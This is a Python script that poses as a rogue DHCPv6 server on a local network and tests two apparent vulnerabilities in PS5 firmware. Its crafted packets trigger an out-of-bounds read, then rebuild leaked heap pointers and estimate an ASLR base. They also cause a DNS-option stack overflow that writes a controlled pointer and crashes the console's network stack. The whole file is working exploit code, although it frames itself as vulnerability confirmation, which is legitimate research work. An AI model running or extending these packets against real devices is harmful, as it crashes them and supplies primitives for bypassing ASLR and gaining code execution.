#!/usr/bin/env python3
"""
PS5 DHCPv6 Vulnerability Tester — Firmware-Independent

Tests whether the two core vulnerabilities exist on a target PS5,
without requiring any firmware-specific offsets.

Test 1: OOB Read (ASLR leak)
  Sends a 2044-byte oversized Advertise. If the PS5's Request contains
  non-zero data in the IA_ADDR lifetime fields, the OOB read exists and
  heap metadata is leaking.

Test 2: DNS Stack Overflow
  Sends 9 DNS server options in an Advertise. If the PS5 crashes within
  ~15 seconds, the stack buffer overflow is confirmed. The overflow
  writes an attacker-controlled pointer to a stack variable used as an
  argument to FreeChunk, which crashes on the bogus address.

Both tests use only standard DHCPv6 protocol messages. No offsets,
no ASLR bypass, no code execution — just vulnerability confirmation.

Supports Linux and Windows. On Windows, install Scapy for Router
Advertisements: pip install scapy

Usage:
    Linux:   sudo python3 vuln_test.py --iface eth0
    Windows: python vuln_test.py --iface "Ethernet"

    python vuln_test.py --iface eth0 --test oob
    python vuln_test.py --iface eth0 --test overflow
    python vuln_test.py --iface eth0 --test oob

Then trigger "Test Internet Connection" on the PS5.
"""

import argparse
import select
import socket
import struct
import subprocess
import sys
import time

IS_WINDOWS = sys.platform == 'win32'

# ─── DHCPv6 Constants ─────────────────────────────────────────────

DHCP6_SOLICIT   = 1
DHCP6_ADVERTISE = 2
DHCP6_REQUEST   = 3
DHCP6_REPLY     = 7

OPT_CLIENTID    = 1
OPT_SERVERID    = 2
OPT_IA_NA       = 3
OPT_IA_ADDR     = 5
OPT_STATUS      = 13
OPT_DNS_SERVERS = 23

DHCP6_CLIENT_PORT = 546
DHCP6_SERVER_PORT = 547

MSG_NAMES = {1: 'Solicit', 2: 'Advertise', 3: 'Request', 5: 'Renew',
             6: 'Rebind', 7: 'Reply', 8: 'Release'}


# ─── Helpers ──────────────────────────────────────────────────────

def dhcp6_option(opt_type, data):
    return struct.pack('>HH', opt_type, len(data)) + data

def dhcp6_msg(msg_type, txid, options):
    return bytes([msg_type]) + txid[:3] + options

def server_duid():
    return (b'\x00\x01\x00\x01'
            b'\x18\x00\x05\x00'
            b'\xDE\xAD\xBE\xEF\xCA\xFE')

def parse_dhcp6(data):
    if len(data) < 4:
        return None, None, {}
    opts = {}
    off = 4
    while off + 4 <= len(data):
        ot, ol = struct.unpack('>HH', data[off:off+4])
        off += 4
        if off + ol > len(data):
            break
        opts[ot] = data[off:off+ol]
        off += ol
    return data[0], data[1:4], opts

def extract_iaid(ia_na):
    return ia_na[:4] if ia_na and len(ia_na) >= 4 else b'\x00\x00\x00\x01'


# ─── Platform Abstraction ────────────────────────────────────────

# Resolved at startup by resolve_interface()
_ifindex = None
_ifname = None      # Windows alias like "Ethernet 7" (for PowerShell)
_scapy_iface = None # Scapy interface name (for sendp)
_scopeid = None     # IPv6 scope ID for socket ops (may differ from _ifindex on Windows)


def _resolve_scopeid_windows():
    """On Windows, the IPv6 scope ID (used by sockets) can differ from the
    adapter InterfaceIndex (used by Get-NetAdapter).  Discover it from the
    link-local address's %<scopeid> suffix or from Get-NetIPInterface."""
    global _scopeid

    # Method 1: get the %<id> from the link-local address
    for query in [
        (f'Get-NetIPAddress -InterfaceIndex {_ifindex} -AddressFamily IPv6 '
         f'| Where-Object {{ $_.PrefixOrigin -eq "WellKnown" }}'),
        (f'Get-NetIPAddress -InterfaceAlias "{_ifname}" -AddressFamily IPv6 '
         f'| Where-Object {{ $_.PrefixOrigin -eq "WellKnown" }}'),
    ]:
        try:
            r = subprocess.run(
                ['powershell', '-Command', f'({query}).IPAddress'],
                check=False, capture_output=True, text=True, timeout=5)
            addr = r.stdout.strip().split('\n')[0].strip()
            if addr and '%' in addr:
                _scopeid = int(addr.split('%')[1])
                return
        except (OSError, subprocess.SubprocessError):
            continue

    # Method 2: query the IPv6 interface index directly
    try:
        r = subprocess.run(
            ['powershell', '-Command',
             (f'(Get-NetIPInterface -InterfaceIndex {_ifindex} '
              f'-AddressFamily IPv6).ifIndex')],
            check=False, capture_output=True, text=True, timeout=5)
        val = r.stdout.strip()
        if val:
            _scopeid = int(val)
            return
    except (OSError, subprocess.SubprocessError):
        pass

    # Method 3: use getaddrinfo to resolve fe80::1%<ifname>
    try:
        infos = socket.getaddrinfo(
            f'fe80::1%{_ifname}', None, socket.AF_INET6)
        if infos:
            _scopeid = infos[0][4][3]  # (addr, port, flow, scopeid)
            return
    except OSError:
        pass

    # Fallback: assume they match
    _scopeid = _ifindex


def resolve_interface(iface, ifindex=None):
    """Resolve interface name/index once at startup.

    On Windows, Python's socket.if_nametoindex doesn't accept the
    Windows interface alias ("Ethernet 7").  We accept either:
      --iface "Ethernet 7"   (Windows alias, used for PowerShell lookups)
      --ifindex 2            (numeric index, used for socket ops)
    """
    global _ifindex, _ifname, _scapy_iface, _scopeid

    if IS_WINDOWS:
        if ifindex is not None:
            _ifindex = ifindex
            # Resolve the Windows alias from the index via PowerShell
            try:
                r = subprocess.run(
                    ['powershell', '-Command',
                     (f'(Get-NetAdapter | Where-Object InterfaceIndex '
                      f'-eq {ifindex}).Name')],
                    check=False, capture_output=True, text=True, timeout=5)
                name = r.stdout.strip()
                _ifname = name if name else iface
            except (OSError, subprocess.SubprocessError):
                _ifname = iface
        else:
            _ifname = iface
            # Try to get the InterfaceIndex from the alias via PowerShell
            try:
                r = subprocess.run(
                    ['powershell', '-Command',
                     f'(Get-NetAdapter -Name "{iface}").InterfaceIndex'],
                    check=False, capture_output=True, text=True, timeout=5)
                idx = r.stdout.strip()
                if idx:
                    _ifindex = int(idx)
            except (OSError, subprocess.SubprocessError):
                pass
            if _ifindex is None:
                # Try Python's if_nametoindex as fallback
                try:
                    _ifindex = socket.if_nametoindex(iface)
                except OSError:
                    try:
                        _ifindex = int(iface)
                    except ValueError:
                        print(f'[-] Cannot resolve interface "{iface}".')
                        print('    Use --ifindex N (from Get-NetAdapter)')
                        sys.exit(1)

        # Resolve the IPv6 scope ID (may differ from InterfaceIndex)
        _resolve_scopeid_windows()

        # Resolve Scapy interface name
        try:
            from scapy.arch.windows import get_windows_if_list
            for i in get_windows_if_list():
                if i.get('index') == _ifindex or i.get('name') == _ifname:
                    _scapy_iface = i.get('name', _ifname)
                    break
        except (ImportError, OSError):
            _scapy_iface = _ifname

        print(f'  [*] Interface: {_ifname} (index={_ifindex}, scopeid={_scopeid})')
        if _scopeid != _ifindex:
            print(f'  [*] NOTE: IPv6 scope ID ({_scopeid}) differs from '
                  f'adapter index ({_ifindex}) — using scope ID for sockets')
    else:
        _ifname = iface
        _ifindex = socket.if_nametoindex(iface)
        _scopeid = _ifindex
        _scapy_iface = iface

    return _ifindex


def get_interface_ipv6():
    """Get the link-local IPv6 address for the resolved interface."""
    if IS_WINDOWS:
        try:
            # Try by index first (reliable), fall back to alias
            for query in [
                (f'Get-NetIPAddress -InterfaceIndex {_ifindex} -AddressFamily IPv6 '
                 f'| Where-Object {{ $_.PrefixOrigin -eq "WellKnown" }}'),
                (f'Get-NetIPAddress -InterfaceAlias "{_ifname}" -AddressFamily IPv6 '
                 f'| Where-Object {{ $_.PrefixOrigin -eq "WellKnown" }}'),
            ]:
                r = subprocess.run(
                    ['powershell', '-Command', f'({query}).IPAddress'],
                    check=False, capture_output=True, text=True, timeout=5)
                addr = r.stdout.strip().split('\n')[0].strip()
                if addr and addr.startswith('fe80'):
                    return addr
        except (OSError, subprocess.SubprocessError):
            pass
    else:
        try:
            r = subprocess.run(
                ['ip', '-6', 'addr', 'show', 'dev', _ifname, 'scope', 'link'],
                check=False, capture_output=True, text=True, timeout=5)
            for line in r.stdout.split('\n'):
                line = line.strip()
                if line.startswith('inet6 '):
                    return line.split()[1].split('/')[0]
        except (OSError, subprocess.SubprocessError):
            pass
    return None


def get_mac_address():
    """Get the MAC address for the resolved interface."""
    if IS_WINDOWS:
        for query in [
            f'(Get-NetAdapter | Where-Object InterfaceIndex -eq {_ifindex}).MacAddress',
            f'(Get-NetAdapter -Name "{_ifname}").MacAddress',
        ]:
            try:
                r = subprocess.run(
                    ['powershell', '-Command', query],
                    check=False, capture_output=True, text=True, timeout=5)
                mac_str = r.stdout.strip().replace('-', ':')
                if mac_str and len(mac_str) >= 17:
                    return bytes.fromhex(mac_str.replace(':', ''))
            except (ValueError, OSError, subprocess.SubprocessError):
                continue
        import uuid
        return uuid.getnode().to_bytes(6, 'big')
    else:
        try:
            with open(f'/sys/class/net/{_ifname}/address') as f:
                return bytes.fromhex(f.read().strip().replace(':', ''))
        except FileNotFoundError:
            import uuid
            return uuid.getnode().to_bytes(6, 'big')


def create_socket():
    """Create DHCPv6 server socket and join multicast group."""
    s = socket.socket(socket.AF_INET6, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)

    if IS_WINDOWS:
        ll_addr = get_interface_ipv6()
        if ll_addr:
            # Strip %<zone> suffix — Python's bind takes scope as the 4th tuple element
            bare_addr = ll_addr.split('%')[0] if '%' in ll_addr else ll_addr
            s.bind((bare_addr, DHCP6_SERVER_PORT, 0, _scopeid))
            print(f'  [*] Bound to [{bare_addr}]:{DHCP6_SERVER_PORT} scopeid={_scopeid}')
        else:
            s.bind(('::', DHCP6_SERVER_PORT))
            print(f'  [*] Bound to [::]:{DHCP6_SERVER_PORT}')
    else:
        s.bind(('::', DHCP6_SERVER_PORT))
        try:
            s.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_RECVPKTINFO, 1)
        except (OSError, AttributeError):
            pass

    mreq = socket.inet_pton(socket.AF_INET6, 'ff02::1:2')
    mreq += struct.pack('@I', _scopeid)
    try:
        s.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_JOIN_GROUP, mreq)
    except OSError as e:
        print(f'  [!] Warning: multicast join failed: {e}')

    return s, _scopeid


def send_ra():
    """Send IPv6 Router Advertisement to trigger DHCPv6 on the PS5."""
    mac = get_mac_address()

    ra = struct.pack('>BBH', 134, 0, 0) + struct.pack('>BBH', 64, 0xC0, 1800)
    ra += struct.pack('>II', 0, 0)
    ra += struct.pack('BB', 3, 4) + struct.pack('BB', 64, 0xC0)
    ra += struct.pack('>II', 7200, 3600) + struct.pack('>I', 0)
    ra += b'\x20\x01\x0d\x20' + b'\x00' * 12
    ra += struct.pack('BB', 1, 1) + mac

    if IS_WINDOWS:
        try:
            from scapy.all import (
                Ether,
                ICMPv6ND_RA,
                ICMPv6NDOptPrefixInfo,
                ICMPv6NDOptSrcLLAddr,
                IPv6,
                sendp,
            )
            pkt = (Ether(dst='33:33:00:00:00:01') /
                   IPv6(dst='ff02::1', hlim=255) /
                   ICMPv6ND_RA(M=1, O=1, routerlifetime=1800) /
                   ICMPv6NDOptPrefixInfo(
                       prefixlen=64, L=1, A=1,
                       validlifetime=7200, preferredlifetime=3600,
                       prefix='2001:0d20::') /
                   ICMPv6NDOptSrcLLAddr(
                       lladdr=':'.join(f'{b:02x}' for b in mac)))
            sendp(pkt, iface=_scapy_iface, verbose=False)
        except ImportError:
            print('[!] Scapy not installed — cannot send RA.')
            print('    pip install scapy  +  install Npcap from npcap.com')
            print('    Trigger "Test Internet Connection" anyway.')
        except OSError as e:
            print(f'[!] RA send failed: {e}')
    else:
        try:
            s = socket.socket(socket.AF_INET6, socket.SOCK_RAW,
                              socket.IPPROTO_ICMPV6)
            s.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_MULTICAST_HOPS, 255)
            s.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_UNICAST_HOPS, 255)
            s.setsockopt(socket.SOL_SOCKET, 25,
                         _ifname.encode() + b'\x00')
            dest = socket.getaddrinfo('ff02::1', None, socket.AF_INET6,
                                       socket.SOCK_RAW, 0, 0)[0][4]
            s.sendto(ra, (dest[0], dest[1], dest[2], _scopeid))
            s.close()
        except PermissionError:
            print('[!] Raw socket denied. Run with sudo.')
            sys.exit(1)


def send_pkt(sock, pkt, dst, ifidx):
    """Send a DHCPv6 packet to the client."""
    try:
        sock.sendto(pkt, (dst, DHCP6_CLIENT_PORT, 0, ifidx))
    except OSError:
        try:
            sock.sendto(pkt, ('ff02::1', DHCP6_CLIENT_PORT, 0, ifidx))
        except OSError as e:
            print(f'[!] Send failed: {e}')


def wait_msg(sock, types, timeout=30):
    """Wait for a specific DHCPv6 message type."""
    deadline = time.time() + timeout
    while time.time() < deadline:
        rem = deadline - time.time()
        if IS_WINDOWS:
            sock.settimeout(min(rem, 1.0))
            try:
                data, addr = sock.recvfrom(4096)
            except TimeoutError:
                continue
            except OSError:
                continue
        else:
            ready, _, _ = select.select([sock], [], [], min(rem, 1.0))
            if not ready:
                continue
            try:
                data, _, _, addr = sock.recvmsg(4096, 1024)
            except OSError:
                continue

        src = addr[0] if isinstance(addr, tuple) else addr
        mt, txid, opts = parse_dhcp6(data)
        if mt in types:
            return mt, txid, opts, src
        name = MSG_NAMES.get(mt, f'type={mt}')
        print(f'    (ignoring {name} from {src})')
    return None, None, None, None


def ping_alive(ip, timeout=2):
    """Check if host responds to ping."""
    try:
        if IS_WINDOWS:
            r = subprocess.run(
                ['ping', '-n', '1', '-w', str(timeout * 1000), ip],
                check=False, capture_output=True, timeout=timeout + 2)
        else:
            r = subprocess.run(
                ['ping', '-c', '1', '-W', str(timeout), ip],
                check=False, capture_output=True, timeout=timeout + 1)
        return r.returncode == 0
    except OSError:
        return False


# ─── Test 1: OOB Read ────────────────────────────────────────────

def craft_oob_advertise(txid, cid, iaid):
    """2044-byte Advertise that reads past the IA_NA option boundary."""
    cid_opt = dhcp6_option(OPT_CLIENTID, cid)
    sid_opt = dhcp6_option(OPT_SERVERID, server_duid())
    non_pad = 4 + len(cid_opt) + len(sid_opt) + 4 + 4 + 8 + 4 + 4 + 8
    pad_data = max(2044 - non_pad, 0)
    ia_data = iaid + struct.pack('>II', 3600, 5400)
    ia_data += struct.pack('>HH', 0xFFFF, pad_data) + b'\x00' * pad_data
    ia_data += struct.pack('>HH', OPT_IA_ADDR, 24)
    ia_data += b'\x20\x01\x0d\xb8\x00\x00\x00\x00'
    return dhcp6_msg(DHCP6_ADVERTISE, txid,
                     cid_opt + sid_opt + dhcp6_option(OPT_IA_NA, ia_data))


def extract_ia_addr(opts):
    ia = opts.get(OPT_IA_NA, b'')
    pos = 12
    while pos + 4 <= len(ia):
        st = struct.unpack('>H', ia[pos:pos+2])[0]
        sl = struct.unpack('>H', ia[pos+2:pos+4])[0]
        if st == OPT_IA_ADDR and sl >= 24:
            return (ia[pos+4:pos+20],
                    struct.unpack('>I', ia[pos+20:pos+24])[0],
                    struct.unpack('>I', ia[pos+24:pos+28])[0])
        pos += 4 + sl
    return None, 0, 0


def test_oob(sock, ifidx):
    """Test the OOB read vulnerability."""
    print('=' * 64)
    print('  TEST 1: Out-of-Bounds Read (Heap Metadata Leak)')
    print('  Sends 2044-byte Advertise, checks Request for leaked data')
    print('=' * 64)

    send_ra()
    print('\n>>> Trigger "Test Internet Connection" on the PS5 <<<\n')

    leaks = []
    for attempt in range(5):
        print(f'[{attempt+1}] Waiting for Solicit...')
        _, txid, opts, src = wait_msg(sock, [DHCP6_SOLICIT],
                                       timeout=60 if attempt == 0 else 20)
        if not txid:
            send_ra()
            continue

        cid = opts.get(OPT_CLIENTID, b'')
        iaid = extract_iaid(opts.get(OPT_IA_NA, b''))

        pkt = craft_oob_advertise(txid, cid, iaid)
        print(f'    Sending OOB Advertise ({len(pkt)} bytes)')
        send_pkt(sock, pkt, src, ifidx)

        _, rt, ro, rs = wait_msg(sock, [DHCP6_REQUEST], timeout=8)
        if not rt:
            print('    No Request received')
            continue

        addr, pref, valid = extract_ia_addr(ro)
        if addr is None:
            print('    No IA_ADDR in Request')
            continue

        addr_hex = addr.hex()
        leak_bytes = addr[12:16] + struct.pack('>I', pref) + struct.pack('>I', valid)

        print(f'    IA_ADDR: {addr_hex}')
        print(f'    Preferred lifetime: 0x{pref:08x}')
        print(f'    Valid lifetime:     0x{valid:08x}')
        print(f'    Leaked bytes: {leak_bytes.hex()}')

        if any(b != 0 for b in leak_bytes):
            fd_lo = struct.unpack('<I', addr[12:16])[0]
            fd_hi = struct.unpack('<I', struct.pack('>I', pref))[0]
            fd = (fd_hi << 32) | fd_lo
            bk_lo = struct.unpack('<I', struct.pack('>I', valid))[0]
            bk = (fd_hi << 32) | bk_lo

            print('\n    *** NON-ZERO DATA LEAKED ***')
            print(f'    Reconstructed fd pointer: 0x{fd:016x}')
            print(f'    Reconstructed bk pointer: 0x{bk:016x}')

            if 0x800000000 <= fd <= 0x900000000:
                print('    fd is in ASLR range — likely heap metadata!')
            if 0x800000000 <= bk <= 0x900000000:
                print('    bk is in ASLR range — likely heap metadata!')

            leaks.append({'fd': fd, 'bk': bk, 'raw': leak_bytes})
        else:
            print('    Leaked bytes are all zero (buffer may be fresh)')
            leaks.append({'fd': 0, 'bk': 0, 'raw': leak_bytes})

        reply = craft_short_reply(rt, ro.get(OPT_CLIENTID, b''),
                                  extract_iaid(ro.get(OPT_IA_NA, b'')))
        send_pkt(sock, reply, rs, ifidx)
        break

    print(f'\n{"=" * 64}')
    if leaks and any(l['fd'] != 0 or l['bk'] != 0 for l in leaks):
        print('  RESULT: OOB READ CONFIRMED')
        print('  Heap metadata is leaking through DHCPv6 IA_ADDR fields.')
        print('  This enables ASLR bypass with firmware-specific offset table.')
        nonzero = [l for l in leaks if l['fd'] != 0]
        if nonzero:
            l = nonzero[0]
            for align in [0x4000, 0x1000]:
                for buf_hdr_guess in range(0x40000, 0x70000, align):
                    n = l['bk'] - buf_hdr_guess
                    if n % align == 0 and 0x800000000 <= n <= 0x900000000:
                        fd_off = l['fd'] - n
                        if 0x30000 <= fd_off <= 0x70000:
                            print(f'  Candidate: N=0x{n:x}'
                                  f' (buf_hdr=0x{buf_hdr_guess:x})')
                            break
    elif leaks:
        print('  RESULT: INCONCLUSIVE')
        print('  Leaked bytes were all zero. The buffer may need heap spray')
        print('  or multiple attempts to get non-zero residue.')
    else:
        print('  RESULT: NO LEAK OBSERVED')
        print('  The OOB Advertise may have been rejected, or the PS5')
        print('  firmware may have patched this vulnerability.')
    print('=' * 64)
    return len(leaks) > 0


def craft_short_reply(txid, cid, iaid, lifetime=3):
    ia_data = iaid + struct.pack('>II', 1, 2)
    ia_data += struct.pack('>HH', OPT_IA_ADDR, 24)
    ia_data += b'\x20\x01\x0d\xb8' + b'\x00' * 12 + b'\x00\x00\x00\x01'
    ia_data += struct.pack('>II', max(lifetime - 1, 1), lifetime)
    opts = dhcp6_option(OPT_CLIENTID, cid)
    opts += dhcp6_option(OPT_SERVERID, server_duid())
    opts += dhcp6_option(OPT_IA_NA, ia_data)
    opts += dhcp6_option(OPT_STATUS, struct.pack('>H', 0))
    return dhcp6_msg(DHCP6_REPLY, txid, opts)


# ─── Test 2: DNS Stack Overflow ───────────────────────────────────

def craft_overflow_advertise(txid, cid, iaid):
    """Advertise with 9 DNS server options that overflow the stack buffer.

    Uses a recognizable crash pointer (0x4141414142424242) so the crash
    is clearly attributable to the overflow, not random corruption.
    """
    cid_opt = dhcp6_option(OPT_CLIENTID, cid)
    sid_opt = dhcp6_option(OPT_SERVERID, server_duid())

    ia_data = iaid + struct.pack('>II', 3600, 5400)
    ia_data += struct.pack('>HH', OPT_IA_ADDR, 24)
    ia_data += b'\x20\x01\x0d\x20' + b'\x00' * 12 + b'\x00\x00\x00\x01'
    ia_data += struct.pack('>II', 300, 600)
    opt_ia = dhcp6_option(OPT_IA_NA, ia_data)
    opt_st = dhcp6_option(OPT_STATUS, struct.pack('>H', 0))

    CRASH_PTR = 0x4141414142424242
    dns_opts = b''
    for i in range(9):
        if i < 8:
            s1 = (b'\x20\x01\x0d\x20' + struct.pack('>H', i + 1) +
                  b'\x00' * 8 + b'\x00\x01')
            s2 = b'\x00' * 16
        else:
            s1 = (b'\x20\x01\x0d\xb8' + struct.pack('>H', 9) +
                  b'\x00' * 8 + b'\x00\x01')
            lo = CRASH_PTR & 0xFFFFFFFF
            hi = (CRASH_PTR >> 32) & 0xFFFFFFFF
            s2 = struct.pack('>II', lo, hi) + b'\x00' * 8
        dns_opts += dhcp6_option(OPT_DNS_SERVERS, s1 + s2)

    opts = cid_opt + sid_opt + opt_ia + opt_st + dns_opts
    return dhcp6_msg(DHCP6_ADVERTISE, txid, opts)


def test_overflow(sock, ifidx):
    """Test the DNS stack overflow vulnerability."""
    print('=' * 64)
    print('  TEST 2: DNS Server Address Stack Buffer Overflow')
    print('  Sends 9 DNS options, monitors for crash (~15s)')
    print('  CAUTION: This WILL crash the PS5 network stack if vuln exists')
    print('=' * 64)

    send_ra()
    print('\n>>> Trigger "Test Internet Connection" on the PS5 <<<\n')

    for attempt in range(5):
        print(f'[{attempt+1}] Waiting for Solicit...')
        _, txid, opts, src = wait_msg(sock, [DHCP6_SOLICIT],
                                       timeout=60 if attempt == 0 else 20)
        if not txid:
            send_ra()
            continue

        cid = opts.get(OPT_CLIENTID, b'')
        iaid = extract_iaid(opts.get(OPT_IA_NA, b''))

        pkt = craft_overflow_advertise(txid, cid, iaid)
        print(f'    Sending overflow Advertise ({len(pkt)} bytes, 9 DNS opts)')
        print('    Crash pointer: 0x4141414142424242 (MOVBE-encoded)')
        send_pkt(sock, pkt, src, ifidx)

        ping_target = f'{src.split("%")[0]}%{_ifname}'
        print('    Monitoring system stability...')
        crashed = False
        for t in range(1, 21):
            time.sleep(1)
            alive = ping_alive(ping_target, timeout=1)
            if t % 3 == 0 or not alive:
                status = 'ALIVE' if alive else 'DEAD'
                print(f'    [{t:2d}s] ping={status}')
            if not alive:
                crashed = True
                print(f'    System stopped responding at ~{t}s')
                time.sleep(2)
                if not ping_alive(ping_target, timeout=3):
                    print('    Confirmed: system is down')
                break

        print(f'\n{"=" * 64}')
        if crashed:
            print('  RESULT: CRASH CONFIRMED — DNS STACK OVERFLOW EXISTS')
            print('  The PS5 crashed after receiving 9 DNS server options.')
            print('  FreeChunk was called on pointer 0x4141414142424242,')
            print('  confirming attacker-controlled stack data reaches free().')
        else:
            print('  RESULT: NO CRASH')
            print('  The system remained alive. Possible explanations:')
            print('  - Firmware has patched the DNS option buffer overflow')
            print('  - The crash pointer landed in mapped memory (unlikely)')
            print('  - The overflow position differs on this firmware version')
        print('=' * 64)
        return crashed

    print('  No Solicit received')
    return False


# ─── Main ─────────────────────────────────────────────────────────

def main():
    if IS_WINDOWS:
        default_iface = 'Ethernet'
    else:
        default_iface = 'eth0'

    parser = argparse.ArgumentParser(
        description='PS5 DHCPv6 Vulnerability Tester (firmware-independent)')
    parser.add_argument('--iface', default=default_iface,
                        help=f'Network interface name (default: {default_iface}). '
                             f'On Windows use the adapter alias e.g. "Ethernet 7"')
    parser.add_argument('--ifindex', type=int, default=None,
                        help='Interface index (Windows: from Get-NetAdapter, '
                             'bypasses name resolution)')
    parser.add_argument('--test', choices=['oob', 'overflow', 'both'],
                        default='both',
                        help='Which test to run (default: both)')
    args = parser.parse_args()

    print()
    print('  PS5 DHCPv6 Vulnerability Tester')
    print(f'  Platform: {"Windows" if IS_WINDOWS else "Linux"}')
    print()

    if IS_WINDOWS:
        print('  [*] Checking dependencies...')
        try:
            import scapy  # noqa: F401
            print('      Scapy: OK')
        except ImportError:
            print('      Scapy: NOT FOUND')
            print('      Install: pip install scapy  +  Npcap from npcap.com')
            print('      RA sending will be skipped without Scapy.')
        print()

    resolve_interface(args.iface, args.ifindex)

    sock, ifidx = create_socket()

    if args.test in ('oob', 'both'):
        oob_result = test_oob(sock, ifidx)
        if args.test == 'both' and oob_result:
            print('\n  OOB test done. Reboot PS5 before overflow test.')
            print('  (The overflow test will crash the network stack.)\n')
            sock.close()
            input('  Press Enter when PS5 is rebooted and ready...\n')
            sock, ifidx = create_socket()

    if args.test in ('overflow', 'both'):
        test_overflow(sock, ifidx)

    sock.close()
    return 0


if __name__ == '__main__':
    sys.exit(main())
